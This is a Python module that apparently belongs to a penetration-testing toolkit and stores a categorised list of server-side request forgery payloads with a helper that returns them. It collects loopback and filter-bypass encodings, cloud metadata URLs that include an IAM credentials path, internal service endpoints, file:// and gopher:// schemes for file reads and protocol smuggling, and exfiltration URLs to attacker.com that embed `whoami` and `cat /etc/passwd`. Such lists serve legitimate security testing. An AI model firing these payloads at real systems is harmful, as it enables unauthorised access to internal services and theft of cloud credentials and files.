# payloads/ssrf.py
"""
Advanced SSRF Payloads (Professional Grade)
- Covers loopback, metadata services, IPv6 tricks, DNS rebinding, alternate encodings, internal services, and exfiltration vectors.
- Includes cloud-specific endpoints (AWS, GCP, Azure, Alibaba, DigitalOcean).
- Useful for enterprise-grade SSRF testing with multiple bypass techniques.
"""

ssrf_payloads = {
    "loopback": [
        "http://127.0.0.1/",
        "http://localhost/",
        "http://[::1]/",
        "http://0/",
        "http://127.1/",
        "http://2130706433/",         # 127.0.0.1 as DWORD
        "http://0177.0.0.1/",         # octal
        "http://0x7f.0x0.0x0.0x1/",   # hex
        "http://[0:0:0:0:0:0:0:1]/",  # expanded IPv6
    ],

    "cloud_metadata": [
        "http://169.254.169.254/latest/meta-data/",                         # AWS
        "http://metadata.google.internal/computeMetadata/v1/",              # GCP
        "http://169.254.169.254/metadata/instance?api-version=2021-02-01",  # Azure
        "http://100.100.100.200/latest/meta-data/",                         # Alibaba
        "http://169.254.169.254/metadata/v1.json",                          # DigitalOcean
        "http://metadata.tencentyun.com/",                                  # Tencent
    ],

    "internal_services": [
        "http://127.0.0.1:2375/version",      # Docker
        "http://127.0.0.1:8080/admin",
        "http://127.0.0.1:9200/_cat/indices", # Elasticsearch
        "http://127.0.0.1:8500/v1/status/leader", # Consul
        "http://127.0.0.1:5000/v2/",          # Private APIs
    ],

    "alt_schemes": [
        "file:///etc/passwd",                    # Local file read
        "file:///c:/windows/win.ini",            # Windows file
        "gopher://127.0.0.1:11211/_stats",       # Memcached
        "gopher://127.0.0.1:25/_HELO localhost", # SMTP
        "dict://127.0.0.1:11211/stat",           # Redis-like
        "ftp://127.0.0.1:21/etc/passwd",
    ],

    "obfuscation": [
        "http://127.0.0.1%09@yourdomain.com/",  # tab in userinfo
        "http://example.com@127.0.0.1/",
        "http://127.0.0.1.nip.io/",             # DNS rebinding
        "http://localtest.me/",                 # resolves to 127.0.0.1
        "http://127.0.0.1:80#@example.com/",    # fragment trick
        "http://[::ffff:127.0.0.1]/",           # IPv6-mapped IPv4
        "HtTp://127.0.0.1/",                    # mixed case
        "http://127.0.0.1%2f%2e%2e/",           # encoded traversal
    ],

    "dns_exfiltration": [
        "http://attacker.com/",                          # simple exfil
        "http://`whoami`.attacker.com/",                 # injection in DNS
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin.attacker.com/",
        "http://127.0.0.1:80/?q=`cat /etc/passwd`.attacker.com/",
    ]
}

def get_ssrf_payloads(category: str = None):
    """
    Retrieve SSRF payloads.
    :param category: (optional) category name (e.g., 'loopback', 'cloud_metadata').
    :return: list of payloads
    """
    if category and category in ssrf_payloads:
        return ssrf_payloads[category]
    return [p for cat in ssrf_payloads.values() for p in cat]
